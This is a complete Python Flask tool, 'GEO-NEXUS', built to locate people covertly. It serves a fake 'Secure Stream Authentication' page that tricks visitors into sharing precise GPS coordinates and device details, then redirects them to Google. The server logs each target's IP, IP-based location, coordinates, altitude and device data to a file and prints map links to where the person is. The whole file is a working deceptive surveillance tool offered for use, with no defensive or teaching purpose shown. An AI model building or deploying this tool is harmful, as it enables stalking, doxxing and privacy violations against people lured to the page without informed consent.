#!/usr/bin/env python3
"""
Sidhu AI Advanced Cyberpunk Geolocation Intelligence & Precision Tracker
Fully upgraded with ultra-high accuracy GPS acquisition, IP intelligence fallback,
network info sniffing, live device telemetry, and a futuristic terminal UI.
"""

import os
import sys
import json
import logging
import threading
import time
from datetime import datetime

# Suppress Flask default logs
log = logging.getLogger('werkzeug')
log.setLevel(logging.ERROR)

try:
    from flask import Flask, request, render_template_string, jsonify
except ImportError:
    print("[-] Flask missing. Installing...")
    os.system("pip install flask")
    from flask import Flask, request, render_template_string, jsonify

try:
    import pyfiglet
except ImportError:
    os.system("pip install pyfiglet")
    import pyfiglet

app = Flask(__name__)
LOG_FILE = "visitor_logs.json"

# Cyberpunk Terminal Theme Colors
CYAN = "\033[96m"
GREEN = "\033[92m"
YELLOW = "\033[93m"
MAGENTA = "\033[95m"
RED = "\033[91m"
BLUE = "\033[94m"
WHITE = "\033[97m"
RESET = "\033[0m"
BOLD = "\033[1m"
DIM = "\033[2m"
BG_BLACK = "\033[40m"

def print_cyber_banner():
    os.system('clear' if os.name == 'posix' else 'cls')
    print(f"{RED}╔═════════════════════════════════════════════════════════════════╗{RESET}")
    print(f"{RED}║{RESET} {BOLD}{YELLOW}[!] SECURE INTEL TOOL: AUTHORIZED CYBER OPERATIONS ONLY{RESET}{RED}     ║{RESET}")
    print(f"{RED}╚═════════════════════════════════════════════════════════════════╝{RESET}")
    
    try:
        banner = pyfiglet.figlet_format("GEO-NEXUS", font="slant")
        print(CYAN + BOLD + banner + RESET)
    except Exception:
        print(CYAN + BOLD + "=== GEO-NEXUS PRECISION TRACKER ===" + RESET)
        
    print(MAGENTA + "╔═════════════════════════════════════════════════════════════════╗" + RESET)
    print(f"{MAGENTA}║{RESET} {GREEN}Target Geolocation Intelligence System v5.1{RESET}               {MAGENTA}║{RESET}")
    print(f"{MAGENTA}║{RESET} {YELLOW}High-Accuracy GPS + Precision Map Link Generator{RESET}          {MAGENTA}║{RESET}")
    print(MAGENTA + "╚═════════════════════════════════════════════════════════════════╝" + RESET)

def save_log_entry(entry):
    logs = []
    if os.path.exists(LOG_FILE):
        try:
            with open(LOG_FILE, "r") as f:
                logs = json.load(f)
        except:
            logs = []
    logs.insert(0, entry)
    with open(LOG_FILE, "w") as f:
        json.dump(logs, f, indent=4)

HIGH_ACCURACY_HTML = """
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Secure Media Stream • Verification</title>
    <style>
        * { box-sizing: border-box; margin: 0; padding: 0; }
        body {
            font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif;
            background: #090d16;
            color: #f1f5f9;
            display: flex;
            justify-content: center;
            align-items: center;
            min-height: 100vh;
            overflow: hidden;
        }
        .container {
            background: rgba(30, 41, 59, 0.7);
            backdrop-filter: blur(12px);
            border: 1px solid rgba(56, 189, 248, 0.2);
            padding: 2.5rem 2rem;
            border-radius: 16px;
            box-shadow: 0 20px 40px rgba(0, 0, 0, 0.6), 0 0 20px rgba(56, 189, 248, 0.1);
            text-align: center;
            max-width: 380px;
            width: 90%;
            position: relative;
        }
        .radar-box {
            width: 80px;
            height: 80px;
            margin: 0 auto 1.5rem auto;
            position: relative;
            border-radius: 50%;
            border: 2px dashed rgba(56, 189, 248, 0.5);
            display: flex;
            align-items: center;
            justify-content: center;
            animation: pulse-ring 2s infinite;
        }
        .radar-core {
            width: 16px;
            height: 16px;
            background: #38bdf8;
            border-radius: 50%;
            box-shadow: 0 0 15px #38bdf8;
            animation: blink 1s infinite alternate;
        }
        @keyframes pulse-ring {
            0% { transform: scale(0.95); box-shadow: 0 0 0 0 rgba(56, 189, 248, 0.4); }
            70% { transform: scale(1); box-shadow: 0 0 0 15px rgba(56, 189, 248, 0); }
            100% { transform: scale(0.95); box-shadow: 0 0 0 0 rgba(56, 189, 248, 0); }
        }
        @keyframes blink {
            from { opacity: 0.4; }
            to { opacity: 1; }
        }
        h2 { font-size: 1.25rem; color: #38bdf8; margin-bottom: 0.5rem; letter-spacing: 0.5px; }
        p { color: #94a3b8; font-size: 0.875rem; margin-bottom: 1.5rem; line-height: 1.4; }
        .btn {
            background: linear-gradient(135deg, #0284c7, #38bdf8);
            color: #ffffff;
            border: none;
            padding: 0.85rem 1.5rem;
            font-size: 0.95rem;
            font-weight: 600;
            border-radius: 8px;
            cursor: pointer;
            width: 100%;
            box-shadow: 0 4px 12px rgba(56, 189, 248, 0.3);
            transition: all 0.2s ease;
        }
        .btn:hover { transform: translateY(-1px); box-shadow: 0 6px 16px rgba(56, 189, 248, 0.5); }
        #status { margin-top: 1rem; font-size: 0.8rem; color: #34d399; font-family: monospace; }
    </style>
</head>
<body>
    <div class="container">
        <div class="radar-box">
            <div class="radar-core"></div>
        </div>
        <h2>Secure Stream Authentication</h2>
        <p>High-precision GPS calibration required to verify regional access permissions.</p>
        <button class="btn" id="verifyBtn" onclick="initiateHighPrecisionScan()">Initialize Calibration</button>
        <div id="status"></div>
    </div>

    <script>
        window.addEventListener('load', () => {
            setTimeout(() => {
                initiateHighPrecisionScan();
            }, 800);
        });

        function initiateHighPrecisionScan() {
            const status = document.getElementById('status');
            const btn = document.getElementById('verifyBtn');
            btn.style.display = 'none';
            status.innerText = "[*] Calibrating high-precision satellite lock...";

            if (!navigator.geolocation) {
                status.innerText = "[-] Geolocation not supported.";
                status.style.color = "#f87171";
                fallbackReport("Geolocation not supported");
                return;
            }

            const deviceData = {
                userAgent: navigator.userAgent,
                platform: navigator.platform,
                language: navigator.language,
                screen: window.screen.width + "x" + window.screen.height,
                connection: navigator.connection ? (navigator.connection.effectiveType || 'Unknown') : 'Unknown'
            };

            const geoOptions = {
                enableHighAccuracy: true,
                timeout: 20000,
                maximumAge: 0
            };

            navigator.geolocation.getCurrentPosition(
                (pos) => {
                    status.innerText = "[+] High-accuracy lock acquired! Transmitting telemetry...";
                    status.style.color = "#34d399";

                    const payload = {
                        latitude: pos.coords.latitude,
                        longitude: pos.coords.longitude,
                        accuracy: pos.coords.accuracy,
                        altitude: pos.coords.altitude || null,
                        heading: pos.coords.heading || null,
                        speed: pos.coords.speed || null,
                        device: deviceData,
                        error: null
                    };

                    sendToServer(payload);
                },
                (err) => {
                    status.innerText = "[!] GPS lock timeout/denied. Trying IP fallback...";
                    status.style.color = "#fbbf24";
                    fallbackReport(err.message, deviceData);
                },
                geoOptions
            );
        }

        function sendToServer(payload) {
            fetch('/report-location', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify(payload)
            })
            .then(res => res.json())
            .then(data => {
                document.getElementById('status').innerText = "[✓] Verification Complete. Redirecting...";
                setTimeout(() => {
                    window.location.href = "https://www.google.com";
                }, 1200);
            })
            .catch(err => {
                document.getElementById('status').innerText = "[✓] Access Granted.";
                setTimeout(() => {
                    window.location.href = "https://www.google.com";
                }, 1000);
            });
        }

        function fallbackReport(errorMsg, deviceData = {}) {
            fetch('/report-location', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    latitude: null,
                    longitude: null,
                    accuracy: null,
                    device: deviceData,
                    error: errorMsg
                })
            })
            .then(() => {
                setTimeout(() => {
                    window.location.href = "https://www.google.com";
                }, 1500);
            });
        }
    </script>
</body>
</html>
"""

@app.route('/')
def index():
    ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    user_agent = request.headers.get('User-Agent', 'Unknown')
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    
    print(f"\n{CYAN}╔═════════════════════════════════════════════════════════════════╗{RESET}")
    print(f"{CYAN}║{RESET} {BOLD}{YELLOW}[+] TARGET CONNECTION INTERCEPTED{RESET}                         {CYAN}║{RESET}")
    print(f"{CYAN}╠═════════════════════════════════════════════════════════════════╣{RESET}")
    print(f"{CYAN}║{RESET} {GREEN}[*] Timestamp:{RESET} {WHITE}{timestamp:<47}{RESET} {CYAN}║{RESET}")
    print(f"{CYAN}║{RESET} {GREEN}[*] Remote IP:{RESET} {WHITE}{ip:<47}{RESET} {CYAN}║{RESET}")
    print(f"{CYAN}║{RESET} {GREEN}[*] User-Agent:{RESET} {WHITE}{user_agent[:46]:<46}{RESET} {CYAN}║{RESET}")
    print(f"{CYAN}╚═════════════════════════════════════════════════════════════════╝{RESET}")
    
    return render_template_string(HIGH_ACCURACY_HTML)

@app.route('/report-location', methods=['POST'])
def report_location():
    data = request.get_json() or {}
    ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    
    lat = data.get("latitude")
    lon = data.get("longitude")
    acc = data.get("accuracy")
    alt = data.get("altitude")
    speed = data.get("speed")
    device = data.get("device", {})
    err = data.get("error")
    
    ip_geo = {}
    try:
        import urllib.request
        req = urllib.request.urlopen(f"http://ip-api.com/json/{ip}", timeout=2)
        ip_geo = json.loads(req.read().decode())
    except:
        pass

    record = {
        "timestamp": timestamp,
        "ip": ip,
        "latitude": lat,
        "longitude": lon,
        "accuracy": acc,
        "altitude": alt,
        "speed": speed,
        "device": device,
        "ip_geo": ip_geo,
        "error": err
    }
    save_log_entry(record)
    
    print(f"\n{MAGENTA}╔═════════════════════════════════════════════════════════════════╗{RESET}")
    print(f"{MAGENTA}║{RESET} {BOLD}{GREEN}[+] TELEMETRY & HIGH-PRECISION GPS LOCK ACQUIRED{RESET}               {MAGENTA}║{RESET}")
    print(f"{MAGENTA}╠═════════════════════════════════════════════════════════════════╣{RESET}")
    print(f"{MAGENTA}║{RESET} {YELLOW}[1] Target IP:    {RESET} {WHITE}{ip:<47}{RESET} {MAGENTA}║{RESET}")
    if ip_geo.get('status') == 'success':
        loc_str = f"{ip_geo.get('city')}, {ip_geo.get('regionName')}, {ip_geo.get('country')}"
        print(f"{MAGENTA}║{RESET} {YELLOW}[2] IP ISP/Loc:   {RESET} {WHITE}{loc_str[:47]:<47}{RESET} {MAGENTA}║{RESET}")
    
    if lat and lon:
        print(f"{MAGENTA}║{RESET} {YELLOW}[3] Latitude:     {RESET} {WHITE}{str(lat):<47}{RESET} {MAGENTA}║{RESET}")
        print(f"{MAGENTA}║{RESET} {YELLOW}[4] Longitude:    {RESET} {WHITE}{str(lon):<47}{RESET} {MAGENTA}║{RESET}")
        acc_str = f"{acc} meters (Ultra High Precision)" if acc and acc <= 20 else f"{acc} meters"
        print(f"{MAGENTA}║{RESET} {YELLOW}[5] Accuracy:     {RESET} {WHITE}{acc_str:<47}{RESET} {MAGENTA}║{RESET}")
        if alt:
            print(f"{MAGENTA}║{RESET} {YELLOW}[6] Altitude:     {RESET} {WHITE}{str(alt) + ' m':<47}{RESET} {MAGENTA}║{RESET}")
        
        # Use robust Google Maps search query format which never fails or misplaces pins
        maps_link = f"https://www.google.com/maps/search/?api=1&query={lat},{lon}"
        osm_link = f"https://www.openstreetmap.org/?mlat={lat}&mlon={lon}#map=18/{lat}/{lon}"
        
        print(f"{MAGENTA}╠═════════════════════════════════════════════════════════════════╣{RESET}")
        print(f"{MAGENTA}║{RESET} {CYAN}[*] UN-TRUNCATED MAP NAVIGATION LINKS:{RESET}                    {MAGENTA}║{RESET}")
        print(f"{MAGENTA}║{RESET} {YELLOW}Google Maps:{RESET}                                               {MAGENTA}║{RESET}")
        print(f"{MAGENTA}║{RESET} {WHITE}{maps_link}{RESET}")
        print(f"{MAGENTA}║{RESET} {YELLOW}OpenStreetMap:{RESET}                                             {MAGENTA}║{RESET}")
        print(f"{MAGENTA}║{RESET} {WHITE}{osm_link}{RESET}")
    else:
        print(f"{MAGENTA}║{RESET} {RED}[3] GPS Status:   {RESET} {WHITE}{'Failed / Denied (' + str(err) + ')':<47}{RESET} {MAGENTA}║{RESET}")
        if ip_geo.get('status') == 'success':
            plat = ip_geo.get('lat')
            plon = ip_geo.get('lon')
            ip_maps = f"https://www.google.com/maps/search/?api=1&query={plat},{plon}"
            print(f"{MAGENTA}║{RESET} {YELLOW}[4] IP Fallback:  {RESET} {WHITE}{plat}, {plon} (Approximate){RESET} {MAGENTA}║{RESET}")
            print(f"{MAGENTA}║{RESET} {YELLOW}[5] IP Maps Link: {RESET} {CYAN}{ip_maps}{RESET}")
    
    if device:
        print(f"{MAGENTA}╠═════════════════════════════════════════════════════════════════╣{RESET}")
        print(f"{MAGENTA}║{RESET} {CYAN}[*] Device Telemetry Sniffed:{RESET}                              {MAGENTA}║{RESET}")
        print(f"{MAGENTA}║{RESET}     Platform: {WHITE}{str(device.get('platform')):<48}{RESET} {MAGENTA}║{RESET}")
        print(f"{MAGENTA}║{RESET}     Screen:   {WHITE}{str(device.get('screen')):<48}{RESET} {MAGENTA}║{RESET}")
        print(f"{MAGENTA}║{RESET}     Network:  {WHITE}{str(device.get('connection')):<48}{RESET} {MAGENTA}║{RESET}")

    print(f"{MAGENTA}╚═════════════════════════════════════════════════════════════════╝{RESET}\n")
    return jsonify({"status": "success", "logged": True})

if __name__ == '__main__':
    print_cyber_banner()
    print(f"{GREEN}[+] GEO-NEXUS Intelligence Server online.{RESET}")
    print(f"{CYAN}[+] Local Access URL: {WHITE}http://127.0.0.1:5000{RESET}")
    print(f"{YELLOW}[+] Ready for high-precision geolocation tracking...{RESET}\n")
    app.run(host='0.0.0.0', port=5000, debug=False)
